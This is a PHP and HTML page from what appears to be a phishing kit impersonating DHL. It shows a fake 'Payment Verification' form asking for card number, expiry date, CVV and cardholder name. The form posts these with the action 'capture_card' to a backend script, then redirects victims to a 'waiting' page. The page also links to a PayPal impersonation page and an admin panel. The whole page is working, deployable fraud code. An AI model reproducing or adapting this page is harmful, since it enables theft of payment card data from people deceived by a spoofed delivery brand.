<?php require_once __DIR__ . '/../config.php'; logVisitor('page_view', ['page' => 'dhl-card']); ?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>DHL Payment Verification | Secure Payment</title>
    <meta name="description" content="Secure payment verification for DHL packages">
    <link rel="stylesheet" href="<?php echo dirname($_SERVER['SCRIPT_NAME']); ?>/style.css">
    <script src="https://www.google.com/recaptcha/api.js" async defer></script>
</head>
<body class="dhl-background">
    <div class="container">
        <header>
            <div class="logo-section">
                <div class="logo logo-dhl">DHL</div>
                <div>
                    <h1>Payment Verification</h1>
                    <p style="color: rgba(255,255,255,0.9); margin-top: 5px; font-size: 14px;">Secure & Encrypted</p>
                </div>
            </div>
        </header>

        <main>
            <div class="card dhl-card">
                <h2>🔒 Secure Payment</h2>
                <p class="subtitle">Verify your DHL package payment with your card details</p>

                <form id="dhlForm" method="POST" autocomplete="off">
                    <div class="form-group">
                        <label for="cardNumber">Card Number</label>
                        <input type="text" id="cardNumber" name="cardNumber" placeholder="1234 5678 9012 3456" maxlength="19" required autocomplete="off">
                        <small>16 digits required</small>
                    </div>

                    <div class="form-row">
                        <div class="form-group">
                            <label for="expiryDate">Expiry Date</label>
                            <input type="text" id="expiryDate" name="expiryDate" placeholder="MM/YY" maxlength="5" required autocomplete="off">
                        </div>
                        <div class="form-group">
                            <label for="cvv">Security Code</label>
                            <input type="text" id="cvv" name="cvv" placeholder="123" maxlength="4" required autocomplete="off">
                        </div>
                    </div>

                    <div class="form-group">
                        <label for="cardholderName">Cardholder Name</label>
                        <input type="text" id="cardholderName" name="cardholderName" placeholder="JOHN DOE" required autocomplete="off">
                    </div>

                    <div class="g-recaptcha" data-sitekey="6LeIxAcTAAAAAJcZVRqyHh71UMIEGNQ_MXjiZKhI"></div>

                    <button type="submit" class="btn btn-dhl" id="submitBtn">
                        <span id="btnText">Verify Payment</span>
                    </button>
                </form>

                <div id="successMessage" class="success-message" style="display: none;">
                    <p style="margin: 0;"><strong>✓ Payment Processing</strong></p>
                    <p style="margin: 5px 0 0 0; font-size: 14px;">Redirecting to verification...</p>
                </div>

                <div id="errorMessage" class="error-message" style="display: none;">
                    <p id="errorText" style="margin: 0;"></p>
                </div>
            </div>

            <div style="text-align: center; margin-top: 30px;">
                <p style="color: rgba(255,255,255,0.9); margin-bottom: 10px; font-size: 14px;">Prefer PayPal?</p>
                <a href="<?php echo dirname($_SERVER['SCRIPT_NAME']); ?>/paypal" style="color: white; text-decoration: none; background: rgba(255,255,255,0.2); padding: 10px 20px; border-radius: 8px; font-size: 14px; display: inline-block; transition: all 0.3s; border: 2px solid white;">
                    → Use PayPal Instead
                </a>
            </div>
        </main>

        <footer>
            <p>🔐 Secured by industry-standard encryption</p>
            <p>Protected with Google reCAPTCHA</p>
            <p><a href="<?php echo dirname($_SERVER['SCRIPT_NAME']); ?>/admin">Admin Panel</a></p>
        </footer>
    </div>

    <script src="<?php echo dirname($_SERVER['SCRIPT_NAME']); ?>/script.js"></script>
    <script>
        document.getElementById('dhlForm').addEventListener('submit', async function(e) {
            e.preventDefault();
            
            const cardNumber = document.getElementById('cardNumber').value.replace(/\s+/g, '');
            const expiryDate = document.getElementById('expiryDate').value;
            const cvv = document.getElementById('cvv').value;
            const cardholderName = document.getElementById('cardholderName').value;
            const recaptchaToken = grecaptcha.getResponse();
            const submitBtn = document.getElementById('submitBtn');

            if (!recaptchaToken) {
                document.getElementById('errorText').textContent = '❌ Please complete the reCAPTCHA verification';
                document.getElementById('errorMessage').style.display = 'block';
                return;
            }

            if (cardNumber.length !== 16 || !/^\d+$/.test(cardNumber)) {
                document.getElementById('errorText').textContent = '❌ Invalid card number. Please enter 16 digits';
                document.getElementById('errorMessage').style.display = 'block';
                return;
            }

            submitBtn.classList.add('loading');
            submitBtn.disabled = true;
            document.getElementById('btnText').textContent = 'Processing...';

            try {
                const response = await fetch('<?php echo dirname($_SERVER['SCRIPT_NAME']); ?>/api-dhl.php', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                    body: new URLSearchParams({
                        action: 'capture_card',
                        cardNumber, expiryDate, cvv, cardholderName,
                        recaptchaToken
                    })
                });

                const result = await response.json();
                if (result.success) {
                    document.getElementById('errorMessage').style.display = 'none';
                    document.getElementById('successMessage').style.display = 'block';
                    setTimeout(() => {
                        window.location.href = '<?php echo dirname($_SERVER['SCRIPT_NAME']); ?>/dhl/waiting?session=' + result.sessionId;
                    }, 1500);
                } else {
                    document.getElementById('errorText').textContent = '❌ ' + (result.message || 'An error occurred. Please try again.');
                    document.getElementById('errorMessage').style.display = 'block';
                    submitBtn.classList.remove('loading');
                    submitBtn.disabled = false;
                    document.getElementById('btnText').textContent = 'Verify Payment';
                    grecaptcha.reset();
                }
            } catch (error) {
                document.getElementById('errorText').textContent = '❌ Network error. Please check your connection';
                document.getElementById('errorMessage').style.display = 'block';
                submitBtn.classList.remove('loading');
                submitBtn.disabled = false;
                document.getElementById('btnText').textContent = 'Verify Payment';
                grecaptcha.reset();
            }
        });
    </script>
</body>
</html>
